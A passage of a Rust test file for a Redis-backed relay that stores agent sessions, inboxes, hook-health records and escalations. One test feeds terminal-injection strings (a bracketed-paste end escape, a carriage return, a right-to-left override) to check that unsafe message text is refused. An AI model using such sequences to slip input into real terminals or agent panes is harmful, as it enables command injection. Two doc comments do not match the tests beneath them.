        .to_string(),
        serde_json::json!({
            "name": name.as_str(),
            "machine": "node-a",
            "kind": "codex",
            "session_id": "codex-session",
            "codex_home": "relative/home",
        })
        .to_string(),
    ];
    for previous in &malformed_previous {
        let _: () = redis::cmd("HSET")
            .arg(&key)
            .arg(name.as_str())
            .arg(previous)
            .query(&mut raw)
            .unwrap();
        r.commit_identity(&IdentityCommit {
            registration: Some(retry.clone()),
            session_name: Some((session.clone(), name.clone())),
            ..IdentityCommit::default()
        })
        .unwrap();
        assert_eq!(
            r.agent(&name).unwrap().unwrap().codex_home,
            Some("/controlled/component/home".into())
        );
        assert_eq!(
            redis::Commands::hget::<_, _, String>(&mut raw, &key, name.as_str()).unwrap(),
            *previous,
            "malformed legacy diagnostics are never copied into owning native authority"
        );
    }
}

/// Tracing: TC-018-06
/// ACs: FR-018-AC-6
///
/// `probe_session` answers the suppressed mark, the cached name and the
/// durable queue of a session together; an unknown session answers the default.
#[test]
fn probe_session_reads_the_suppression_and_queue_together() {
    let Some(mut r) = relay("probe-session") else {
        return;
    };
    assert_eq!(
        r.probe_session(&"sid-none".parse().unwrap()).unwrap(),
        relay_core::SessionProbe::default()
    );
    let reg = reg_at("qsl", "sid-1", "w1:p1");
    r.enroll(
        reg.clone(),
        source("node-a", "sid-1", "w1:p1", "store", "qsl"),
    );
    r.commit_identity(&IdentityCommit {
        session_name: Some(("sid-1".parse().unwrap(), reg.name.clone())),
        suppress_session: Some("sid-fork".parse().unwrap()),
        registration: None,
    })
    .unwrap();

    let named = r.probe_session(&"sid-1".parse().unwrap()).unwrap();
    assert_eq!(named.name, Some(reg.name));
    assert!(!named.suppressed);
    let fork = r.probe_session(&"sid-fork".parse().unwrap()).unwrap();
    assert!(fork.suppressed && fork.name.is_none());

    // A key of the wrong type reads as absent instead of failing the probe.
    let url = std::env::var("IX_RELAY_TEST_URL").unwrap();
    let mut raw = redis::Client::open(url).unwrap().get_connection().unwrap();
    let () = redis::cmd("LPUSH")
        .arg(format!(
            "test:{}:probe-session:session:sid-bad",
            std::process::id()
        ))
        .arg("x")
        .query(&mut raw)
        .unwrap();
    let bad = r.probe_session(&"sid-bad".parse().unwrap()).unwrap();
    assert_eq!(bad, relay_core::SessionProbe::default());
}

/// An empty commit writes nothing at all.
#[test]
fn session_and_suppression_keys_expire_after_thirty_days() {
    let Ok(url) = std::env::var("IX_RELAY_TEST_URL") else {
        eprintln!("skipping session_and_suppression_keys_expire: IX_RELAY_TEST_URL unset");
        return;
    };
    let prefix = format!("test:{}:commit-ttl:", std::process::id());
    let mut r = Store::connect(&url, prefix.clone());
    let reg = reg_at("qsl", "sid-1", "w1:p1");
    r.enroll(
        reg.clone(),
        source("node-a", "sid-1", "w1:p1", "store", "qsl"),
    );
    r.commit_identity(&IdentityCommit {
        session_name: Some(("sid-1".parse().unwrap(), reg.name)),
        suppress_session: Some("sid-fork".parse().unwrap()),
        registration: None,
    })
    .unwrap();
    let mut raw = redis::Client::open(url).unwrap().get_connection().unwrap();
    let thirty_days: i64 = 30 * 24 * 60 * 60;
    for key in ["session:sid-1", "suppressed:sid-fork"] {
        let ttl: i64 = redis::cmd("TTL")
            .arg(format!("{prefix}{key}"))
            .query(&mut raw)
            .unwrap();
        assert!(
            (thirty_days - 60..=thirty_days).contains(&ttl),
            "{key} ttl {ttl}"
        );
    }
}

/// The admitted M16 generation is independent of cache hints. Cache and
/// suppression changes from one commit still form one observable transaction.
#[test]
#[trace("FR-008-AC-7")]
fn commit_identity_cache_and_suppression_are_never_observed_half_applied() {
    let Ok(url) = std::env::var("IX_RELAY_TEST_URL") else {
        eprintln!(
            "skipping commit_identity_is_never_observed_half_applied: IX_RELAY_TEST_URL unset"
        );
        return;
    };
    let prefix = format!("test:{}:commit-atomic:", std::process::id());
    let mut writer = Store::connect(&url, prefix.clone());
    let reg = reg_at("code", "sid-1", "w1:p1");
    writer.enroll(
        reg.clone(),
        source("node-a", "sid-1", "w1:p1", "store", "code"),
    );
    let original = writer.registration_for_queue(&reg.name).unwrap();
    let mut raw = redis::Client::open(url.as_str())
        .unwrap()
        .get_connection()
        .unwrap();
    let keys = [
        format!("{prefix}session:sid-1"),
        format!("{prefix}suppressed:sid-fork"),
    ];
    let _: usize = redis::Commands::del(&mut raw, &keys).unwrap();
    let stop = std::sync::Arc::new(std::sync::atomic::AtomicBool::new(false));
    let ready = std::sync::Arc::new(std::sync::Barrier::new(2));
    let reader = {
        let stop = std::sync::Arc::clone(&stop);
        let url = url.clone();
        let prefix = prefix.clone();
        let ready = ready.clone();
        thread::spawn(move || {
            let mut raw = redis::Client::open(url).unwrap().get_connection().unwrap();
            let mut torn = 0u32;
            let mut checks = 0u32;
            let first: (bool, bool) = redis::pipe()
                .atomic()
                .exists(format!("{prefix}session:sid-1"))
                .exists(format!("{prefix}suppressed:sid-fork"))
                .query(&mut raw)
                .unwrap();
            assert_eq!(first, (false, false));
            checks += 1;
            ready.wait();
            while !stop.load(std::sync::atomic::Ordering::Relaxed) {
                for _ in 0..200 {
                    let (cached, suppressed): (bool, bool) = redis::pipe()
                        .atomic()
                        .exists(format!("{prefix}session:sid-1"))
                        .exists(format!("{prefix}suppressed:sid-fork"))
                        .query(&mut raw)
                        .unwrap();
                    checks += 1;
                    if cached != suppressed {
                        torn += 1;
                    }
                }
            }
            (torn, checks)
        })
    };
    ready.wait();
    for _ in 0..200 {
        let _: usize = redis::Commands::del(&mut raw, &keys).unwrap();
        writer
            .commit_identity(&IdentityCommit {
                registration: None,
                session_name: Some(("sid-1".parse().unwrap(), reg.name.clone())),
                suppress_session: Some("sid-fork".parse().unwrap()),
            })
            .unwrap();
    }
    stop.store(true, std::sync::atomic::Ordering::Relaxed);
    let (torn, checks) = reader.join().unwrap();
    assert!(checks > 0);
    assert_eq!(writer.registration_for_queue(&reg.name).unwrap(), original);
    assert_eq!(
        writer
            .probe_session(&"sid-1".parse().unwrap())
            .unwrap()
            .name,
        Some(reg.name)
    );
    assert!(
        writer
            .probe_session(&"sid-fork".parse().unwrap())
            .unwrap()
            .suppressed
    );
    assert_eq!(
        torn, 0,
        "{torn} of {checks} reads saw a half-applied commit"
    );
}

// ---- hook health stream (AGE-2033) ----------------------------------------

fn health_entry(n: usize) -> HookHealthEntry {
    HookHealthEntry {
        id: Some(format!("id-{n}")),
        machine: "hub".parse().unwrap(),
        lead: n.is_multiple_of(2).then(|| "qsl-lead".to_owned()),
        record: format!("{{\"n\":{n}}}"),
    }
}

#[test]
fn hook_health_round_trips_records_with_their_machine_and_lead_in_order() {
    let Some(mut r) = relay("health-round-trip") else {
        return;
    };
    assert!(r.hook_health(10).unwrap().entries.is_empty());
    let entries: Vec<HookHealthEntry> = (0..3).map(health_entry).collect();
    r.push_hook_health(&entries).unwrap();
    assert_eq!(r.hook_health(10).unwrap().entries, entries);
    // Pushing nothing is a no-op, not an error.
    r.push_hook_health(&[]).unwrap();
    assert_eq!(r.hook_health(10).unwrap().entries, entries);
}

/// A raw connection to the test Redis, for looking at what the store wrote.
fn raw(test: &str) -> Option<(redis::Connection, String)> {
    let url = std::env::var("IX_RELAY_TEST_URL").ok()?;
    let conn = redis::Client::open(url).unwrap().get_connection().unwrap();
    Some((conn, format!("test:{}:{test}:", std::process::id())))
}

/// Tracing: TC-030-12
/// ACs: FR-030-AC-12
///
/// A record offered again is skipped by its id, in the same request that adds the new ones:
/// pushing the same entries twice, and pushing an overlapping chunk, leave each id on the
/// stream once; the call says how many it added.
#[test]
fn tc_030_12_a_record_id_reaches_the_stream_once_however_often_it_is_offered() {
    let Some(mut r) = relay("health-once") else {
        return;
    };
    let first: Vec<HookHealthEntry> = (0..5).map(health_entry).collect();
    assert_eq!(r.push_hook_health(&first).unwrap(), 5);
    assert_eq!(
        r.push_hook_health(&first).unwrap(),
        0,
        "all already shipped"
    );
    let overlap: Vec<HookHealthEntry> = (3..8).map(health_entry).collect();
    assert_eq!(
        r.push_hook_health(&overlap).unwrap(),
        3,
        "only 5, 6 and 7 are new"
    );
    let all = r.hook_health(100).unwrap();
    let ids: Vec<&str> = all.entries.iter().filter_map(|e| e.id.as_deref()).collect();
    assert_eq!(
        ids,
        [
            "id-0", "id-1", "id-2", "id-3", "id-4", "id-5", "id-6", "id-7"
        ]
    );
    // Records that look alike are distinct records with distinct ids: both are kept.
    let alike = |id: &str| HookHealthEntry {
        id: Some(id.into()),
        ..health_entry(0)
    };
    assert_eq!(r.push_hook_health(&[alike("a"), alike("b")]).unwrap(), 2);
    // A chunk that repeats an id within itself adds it once.
    assert_eq!(r.push_hook_health(&[alike("c"), alike("c")]).unwrap(), 1);
}

/// Tracing: TC-030-12
/// ACs: FR-030-AC-12
///
/// Two ships racing with the same records add each once.
#[test]
fn tc_030_12_two_overlapping_ships_add_each_record_once() {
    let Some(mut r) = relay("health-race") else {
        return;
    };
    let url = std::env::var("IX_RELAY_TEST_URL").unwrap();
    let prefix = format!("test:{}:health-race:", std::process::id());
    let entries: Vec<HookHealthEntry> = (0..300).map(health_entry).collect();
    let handles: Vec<_> = (0..2)
        .map(|_| {
            let (url, prefix, entries) = (url.clone(), prefix.clone(), entries.clone());
            thread::spawn(move || {
                let mut other = Relay::connect(&url, Duration::from_secs(5))
                    .unwrap()
                    .with_prefix(prefix);
                for chunk in entries.chunks(50) {
                    other.push_hook_health(chunk).unwrap();
                }
            })
        })
        .collect();
    for h in handles {
        h.join().unwrap();
    }
    let read = r.hook_health(1_000).unwrap();
    assert_eq!(read.entries.len(), 300, "each id once");
    assert_eq!(read.distinct().len(), 300);
}

/// The record of shipped ids is bounded (NFR-002): past 2,000 ids the oldest are
/// forgotten, and an entry with no id is always added.
#[test]
fn the_record_of_shipped_ids_is_bounded() {
    let Some(mut r) = relay("health-bounded") else {
        return;
    };
    let entries: Vec<HookHealthEntry> = (0..2_300).map(health_entry).collect();
    for chunk in entries.chunks(200) {
        r.push_hook_health(chunk).unwrap();
    }
    let (mut conn, prefix) = raw("health-bounded").unwrap();
    let kept: usize = redis::cmd("ZCARD")
        .arg(format!("{prefix}health:hooks-shipped"))
        .query(&mut conn)
        .unwrap();
    assert_eq!(kept, 2_000);
    let ttl: i64 = redis::cmd("PTTL")
        .arg(format!("{prefix}health:hooks-shipped"))
        .query(&mut conn)
        .unwrap();
    assert!(ttl > 0 && ttl <= 24 * 60 * 60 * 1000, "{ttl}");
    let anonymous = HookHealthEntry {
        id: None,
        ..health_entry(1)
    };
    assert_eq!(
        r.push_hook_health(&[anonymous.clone(), anonymous]).unwrap(),
        2
    );
}

/// The reader counts an id once: a stream that holds one id twice (it aged out of the
/// shipped record in between) is one record.
#[test]
fn a_reader_counts_a_record_id_once() {
    let Some((mut conn, prefix)) = raw("health-distinct") else {
        return;
    };
    let mut r = relay("health-distinct").unwrap();
    for _ in 0..2 {
        let _id: String = redis::cmd("XADD")
            .arg(format!("{prefix}health:hooks"))
            .arg("*")
            .arg("machine")
            .arg("hub")
            .arg("lead")
            .arg("")
            .arg("id")
            .arg("same")
            .arg("rec")
            .arg("{}")
            .query(&mut conn)
            .unwrap();
    }
    let read = r.hook_health(10).unwrap();
    assert_eq!(read.entries.len(), 2);
    assert_eq!(read.distinct().len(), 1);
}

/// The stream is capped: a flood keeps roughly the newest entries, never all.
#[test]
fn hook_health_is_capped() {
    let Some(mut r) = relay("health-capped") else {
        return;
    };
    let entries: Vec<HookHealthEntry> = (0..3_000).map(health_entry).collect();
    r.push_hook_health(&entries).unwrap();
    let kept = r.hook_health(10_000).unwrap().entries;
    assert!(kept.len() < entries.len(), "kept {}", kept.len());
    assert!(kept.len() >= 1_000, "kept {}", kept.len());
    assert_eq!(kept.last(), entries.last(), "the newest survives");
}

// ---- registrations_for_pane (AGE-2018 PR review, finding 4) --------------

#[test]
fn registrations_for_pane_returns_the_most_recently_seen_first() {
    let Some(mut r) = relay("regs-for-pane") else {
        return;
    };
    let older = reg_at("older", "sid-old", "w1:p1");
    let newer = reg_at("newer", "sid-new", "w1:p1");
    r.enroll(
        older.clone(),
        source("node-a", "sid-old", "w1:p1", "store", "older"),
    );
    r.enroll(
        newer.clone(),
        source("node-a", "sid-new", "w1:p1", "store", "newer"),
    );
    let regs = r
        .registrations_for_pane(&PaneRef::new(
            "node-a".parse().unwrap(),
            "w1:p1".parse().unwrap(),
        ))
        .unwrap();
    assert_eq!(regs.len(), 2);
    assert_eq!(regs[0].name, newer.name);
    assert_eq!(regs[1].name, older.name);
    assert!(regs[0].last_seen_ms >= regs[1].last_seen_ms);
}

#[test]
fn registrations_for_pane_is_empty_for_an_unknown_pane() {
    let Some(mut r) = relay("regs-for-pane-unknown") else {
        return;
    };
    register(&mut r, "qsl");
    assert!(
        r.registrations_for_pane(&PaneRef::new(
            "node-a".parse().unwrap(),
            "w9:p9".parse().unwrap()
        ))
        .unwrap()
        .is_empty()
    );
}

/// AGE-2026: pane ids repeat across machines, so a pane lookup is scoped by
/// machine (normalized on both sides) and never returns another machine's lead.
#[test]
fn registrations_for_pane_is_scoped_to_the_machine() {
    let Some(mut r) = relay("regs-for-pane-machine") else {
        return;
    };
    let mut hub = reg_at("hub-lead", "sid-l", "w1:p1");
    hub.machine = "hub".parse().unwrap();
    hub.name = AgentName::for_session(&hub.machine, hub.session_id.as_ref().unwrap());
    let node = reg_at("node-a-lead", "sid-t", "w1:p1");
    r.enroll(
        hub.clone(),
        source("hub", "sid-l", "w1:p1", "store", "hub-lead"),
    );
    r.enroll(
        node.clone(),
        source("node-a", "sid-t", "w1:p1", "store", "node-a-lead"),
    );
    let names = |regs: Vec<Registration>| regs.into_iter().map(|r| r.name).collect::<Vec<_>>();
    assert_eq!(
        names(
            r.registrations_for_pane(&PaneRef::new(
                "hub".parse().unwrap(),
                "w1:p1".parse().unwrap()
            ))
            .unwrap()
        ),
        [hub.name]
    );
    assert_eq!(
        names(
            r.registrations_for_pane(&PaneRef::new(
                "Node-A.local".parse().unwrap(),
                "w1:p1".parse().unwrap()
            ))
            .unwrap()
        ),
        [node.name]
    );
    assert!(
        r.registrations_for_pane(&PaneRef::new(
            "node-b".parse().unwrap(),
            "w1:p1".parse().unwrap()
        ))
        .unwrap()
        .is_empty()
    );
}

// ---- mixed-version registries (AGE-2026) ----------------------------------

/// A record with a field this binary does not know still decodes, and a
/// corrupt record is reported instead of failing the whole listing.
#[test]
#[trace("FR-008-AC-4", "FR-008-AC-7")]
fn agents_returns_the_decodable_registrations_and_reports_the_rest() {
    let Ok(url) = std::env::var("IX_RELAY_TEST_URL") else {
        eprintln!("skipping agents_returns_the_decodable_registrations: IX_RELAY_TEST_URL unset");
        return;
    };
    let prefix = format!("test:{}:agents-skip:", std::process::id());
    let mut r = Store::connect(&url, prefix.clone());
    register(&mut r, "plain-lead");
    register(&mut r, "newer-lead");
    register(&mut r, "broken-lead");

    let mut raw = redis::Client::open(url).unwrap().get_connection().unwrap();
    let key = format!("{prefix}machine-authority:v2");
    let field = |record: &NativeRecord| {
        format!(
            "metadata/{}",
            serde_json::to_string(&record.subject).unwrap()
        )
    };
    let newer_field = field(&r.records[&name("newer-lead")]);
    let broken_field = field(&r.records[&name("broken-lead")]);
    let previous: String = redis::Commands::hget(&mut raw, &key, &newer_field).unwrap();
    let mut newer: serde_json::Value = serde_json::from_str(&previous).unwrap();
    newer["value"]["from_the_future"] = true.into();
    let _: () = redis::Commands::hset(&mut raw, &key, &newer_field, newer.to_string()).unwrap();
    let _: () = redis::Commands::hset(&mut raw, &key, &broken_field, "{not json").unwrap();

    let listed = r.agents().unwrap();
    assert_eq!(
        listed
            .registrations
            .iter()
            .map(|a| a.name.clone())
            .collect::<Vec<_>>(),
        [name("newer-lead"), name("plain-lead")]
    );
    assert_eq!(listed.skipped.len(), 1);
    assert_eq!(listed.skipped[0].field, broken_field);
    assert!(matches!(listed.skipped[0].error, Error::Decode { .. }));
    // Lookups by pane read through the same tolerant path.
    assert!(
        r.registrations_for_pane(&PaneRef::new(
            "hub".parse().unwrap(),
            "w1:p1".parse().unwrap()
        ))
        .unwrap()
        .is_empty()
    );
}

/// AGE-2026: text an agent cannot safely be shown is refused, not queued.
#[test]
fn send_refuses_text_with_an_escape_or_carriage_return() {
    let Some(mut r) = relay("send-unsafe") else {
        return;
    };
    register(&mut r, "tl-lead");
    for (text, codepoint, offset) in [
        ("hi\u{1b}[201~", 0x1b_u32, 2_usize),
        ("a\rb", 0x0d, 1),
        ("x\u{202e}y", 0x202e, 1),
    ] {
        let err = r.send(&msg("qsl-lead", "tl-lead", text, 1)).unwrap_err();
        assert!(
            matches!(err, Error::UnsafeMessageText { codepoint: c, byte_offset: o }
                if c == codepoint && o == offset),
            "{text:?}: {err:?}"
        );
    }
    assert_eq!(r.inbox_len(&name("tl-lead")).unwrap(), 0);
    r.send(&msg("qsl-lead", "tl-lead", "plain\nmulti\tline", 1))
        .unwrap();
}

/// AGE-2026: an escalation id becomes part of a Redis key, so an index entry
/// that could alias another key (`seq`) is reported, never looked up.
#[test]
fn list_reports_an_index_entry_that_is_not_a_valid_escalation_id() {
    let Ok(url) = std::env::var("IX_RELAY_TEST_URL") else {
        eprintln!("skipping list_reports_an_index_entry: IX_RELAY_TEST_URL unset");
        return;
    };
    let prefix = format!("test:{}:list-alias-id:", std::process::id());
    let mut r = Relay::connect(&url, Duration::from_secs(2))
        .unwrap()
        .with_prefix(prefix.clone());
    let good = r.escalate(new_escalation("AGE-1", "qsl-lead")).unwrap();
    let mut raw = redis::Client::open(url).unwrap().get_connection().unwrap();
    let _: () = redis::cmd("ZADD")
        .arg(format!("{prefix}esc:index"))
        .arg(1)
        .arg("seq")
        .query(&mut raw)
        .unwrap();

    let listed = r.list(None).unwrap();
    assert_eq!(listed.escalations.len(), 1);
    assert_eq!(listed.escalations[0].id, good.id);
    assert_eq!(listed.rejected.len(), 1);
    assert_eq!(listed.rejected[0].0, "seq");
    assert!(matches!(
        listed.rejected[0].1,
        Error::InvalidEscalationId { .. }
    ));
}

/// AGE-2026 review: refreshing a place must not erase members a newer binary
/// wrote into the registration.
#[test]
fn refresh_place_keeps_registration_members_this_binary_does_not_know() {
    let Ok(url) = std::env::var("IX_RELAY_TEST_URL") else {
        eprintln!("skipping refresh_place_keeps: IX_RELAY_TEST_URL unset");
        return;
    };
    let prefix = format!("test:{}:refresh-unknown:", std::process::id());
    let mut r = Relay::connect(&url, Duration::from_secs(2))
        .unwrap()
        .with_prefix(prefix.clone());
    let mut raw = redis::Client::open(url).unwrap().get_connection().unwrap();
    let _: () = redis::cmd("HSET")
        .arg(format!("{prefix}agents"))
        .arg("newer-lead")
        .arg(r#"{"name":"newer-lead","machine":"hub","kind":"claude","session_id":null,"cwd":null,"last_seen_ms":1,"from_the_future":{"a":[1,2]}}"#)
        .query(&mut raw)
        .unwrap();
    let place = relay_core::Place {
        workspace: "EA".into(),
        tab: "code".into(),
        herdr_ids: None,
    };
    let before: String =
        redis::Commands::hget(&mut raw, format!("{prefix}agents"), "newer-lead").unwrap();
    assert_eq!(
        r.refresh_place(&name("newer-lead"), &place, 5, true)
            .unwrap(),
        PlaceRefresh::Unchanged
    );

    let stored: String = redis::cmd("HGET")
        .arg(format!("{prefix}agents"))
        .arg("newer-lead")
        .query(&mut raw)
        .unwrap();
    let value: serde_json::Value = serde_json::from_str(&stored).unwrap();
    assert_eq!(value["from_the_future"], serde_json::json!({"a": [1, 2]}));
    assert_eq!(
        stored, before,
        "unqualified legacy diagnostics retain exact unknown bytes"
    );
    assert!(r.agent(&name("newer-lead")).unwrap().is_none());
}

// ---- prune (AGE-2018 PR review, finding 7) -------------------------------

#[test]
fn prune_of_an_unregistered_name_is_a_no_op() {
    let Some(mut r) = relay("prune-noop") else {
        return;
    };
    assert_eq!(r.prune(&name("never-registered"), 1).unwrap(), None);
}

/// AGE-2026 review: a lead that re-registers between the watcher's registry
/// snapshot and its prune keeps its fresh registration.
#[test]
fn a_session_starts_out_not_suppressed() {
    let Some(mut r) = relay("suppressed-default") else {
        return;
    };
    assert!(
        !r.probe_session(&"sid-1".parse().unwrap())
            .unwrap()
            .suppressed
    );
}

#[test]
fn remembering_a_session_as_suppressed_makes_is_suppressed_true() {
    let Some(mut r) = relay("suppressed-remember") else {
        return;
    };
    r.commit_identity(&IdentityCommit {
        suppress_session: Some("sid-1".parse().unwrap()),
        ..IdentityCommit::default()
    })
    .unwrap();
    assert!(
        r.probe_session(&"sid-1".parse().unwrap())
            .unwrap()
            .suppressed
    );
    // A different, never-suppressed session is unaffected.
    assert!(
        !r.probe_session(&"sid-2".parse().unwrap())
            .unwrap()
            .suppressed
    );
}

// ---- watcher wake-up primitives (AGE-2028) --------------------------------

/// Tracing: TC-038-01
/// ACs: FR-038-AC-1
///
/// One pipelined request answers every inbox length, in order, and a key of the
/// wrong type is that entry's error, not everyone's.
#[test]
fn inbox_lens_answers_every_lead_in_one_request_and_isolates_a_bad_key() {
    let Some(mut r) = relay("inbox-lens") else {
        return;
    };
    for lead in ["lens-a", "lens-b", "lens-c"] {
        register(&mut r, lead);
    }
    r.send(&msg("lens-a", "lens-b", "one", 1)).unwrap();
    r.send(&msg("lens-a", "lens-b", "two", 2)).unwrap();
    assert!(r.inbox_lens(&[]).unwrap().is_empty());

    let names = [name("lens-a"), name("lens-b"), name("lens-c")];
    let refs: Vec<&AgentName> = names.iter().collect();
    let lens: Vec<usize> = r
        .inbox_lens(&refs)
        .unwrap()
        .into_iter()
        .map(|len| len.unwrap())
        .collect();
    assert_eq!(lens, [0, 2, 0]);

    // A string where the inbox list should be: only that lead's entry fails.
    let url = std::env::var("IX_RELAY_TEST_URL").unwrap();
    let mut raw = redis::Client::open(url).unwrap().get_connection().unwrap();
    let () = redis::cmd("SET")
        .arg(format!(
            "test:{}:inbox-lens:inbox:{}",
            std::process::id(),
            name("lens-c")
        ))
        .arg("not a list")
        .query(&mut raw)
        .unwrap();
    let lens = r.inbox_lens(&refs).unwrap();
    assert_eq!(lens[1].as_ref().unwrap(), &2);
    assert!(lens[2].as_ref().is_err_and(|e| !e.is_connection()));
}

/// Tracing: TC-038-02
/// ACs: FR-038-AC-2
///
/// A wait started after the tail id was read returns for a send that came
/// after it, whether the send lands before or during the wait, and returns
/// `false` when nothing was sent.
#[test]
fn wait_for_log_returns_for_a_send_after_the_tail_and_not_otherwise() {
    let Some(mut r) = relay("wait-for-log") else {
        return;
    };
    register(&mut r, "wait-lead");
    r.send(&msg("wait-lead", "wait-lead", "old", 1)).unwrap();
    let tail = r.log_tail_id().unwrap();
    assert_ne!(tail, "0-0", "the log has the old entry");
    assert!(
        !r.wait_for_log(&tail, Duration::from_millis(50)).unwrap(),
        "nothing newer than the tail"
    );

    let url = std::env::var("IX_RELAY_TEST_URL").unwrap();
    let prefix = format!("test:{}:wait-for-log:", std::process::id());
    let sender = thread::spawn(move || {
        let mut other = Relay::connect(&url, Duration::from_secs(2))
            .unwrap()
            .with_prefix(prefix)
            .with_machine_policies(policies());
        other
            .send(&msg("wait-lead", "wait-lead", "new", 2))
            .unwrap();
    });
    assert!(
        r.wait_for_log(&tail, Duration::from_secs(5)).unwrap(),
        "woken by the send"
    );
    sender.join().unwrap();
    assert_ne!(r.log_tail_id().unwrap(), tail, "the tail moved");
    // The connection still works, with its own timeout back.
    assert_eq!(r.inbox_len(&name("wait-lead")).unwrap(), 2);
}

/// A fresh Redis has no log: the tail is the start of the stream.
#[test]
fn the_tail_of_an_empty_log_is_the_start() {
    let Some(mut r) = relay("empty-log-tail") else {
        return;
    };
    assert_eq!(r.log_tail_id().unwrap(), "0-0");
}

/// Tracing: TC-038-09
/// ACs: FR-038-AC-9
///
/// A requeue wakes a watcher blocked on the log (so an idle lead whose batch
/// was put back is looked at now, not at the next sweep), and the wake entry
/// never shows up as a message in the history.
#[test]
fn a_requeue_wakes_the_log_and_is_not_a_message() {
    let Some(mut r) = relay("requeue-wake") else {
        return;
    };
    register(&mut r, "rq-lead");
    r.send(&msg("rq-lead", "rq-lead", "once", 1)).unwrap();
    let popped = r.pop_inbox(&name("rq-lead"), MAX).unwrap();
    let tail = r.log_tail_id().unwrap();
    assert!(!r.wait_for_log(&tail, Duration::from_millis(50)).unwrap());
    r.requeue_front(&name("rq-lead"), &popped.messages).unwrap();
    assert!(
        r.wait_for_log(&tail, Duration::from_secs(2)).unwrap(),
        "woken"
    );
    assert_eq!(
        r.log(0, 10).unwrap().len(),
        1,
        "history holds the one message"
    );
    assert_eq!(r.inbox_len(&name("rq-lead")).unwrap(), 1);
}

// ---- the demotion compares the machine (AGE-2027 PR review, finding 4) ------

fn reg_at(name_str: &str, session_id: &str, pane: &str) -> Registration {
    let machine = "node-a".parse().unwrap();
    let session = session_id.parse().unwrap();
    Registration {
        name: AgentName::for_session(&machine, &session),
        machine,
        kind: "claude".into(),
        session_id: Some(session.clone()),
        cwd: None,
        codex_home: None,
        herdr_pane: Some(pane.parse().unwrap()),
        place: Some(Place {
            workspace: "store".into(),
            tab: name_str.into(),
            herdr_ids: Some(HerdrPlaceIds {
                workspace: "w1".parse().unwrap(),
                tab: format!("w1:t-{pane}").parse().unwrap(),
                pane: pane.parse().unwrap(),
                session_id: session,
                verified_at_ms: 1,
            }),
        }),
        last_seen_ms: 1,
    }
}

fn remember_session(r: &mut Store, session_id: &str, n: &str) {
    let reg = reg_at(n, session_id, &format!("w1:p-{n}"));
    r.enroll(
        reg.clone(),
        source("node-a", session_id, &format!("w1:p-{n}"), "store", n),
    );
    r.commit_identity(&IdentityCommit {
        session_name: Some((session_id.parse().unwrap(), reg.name)),
        ..IdentityCommit::default()
    })
    .unwrap();
}
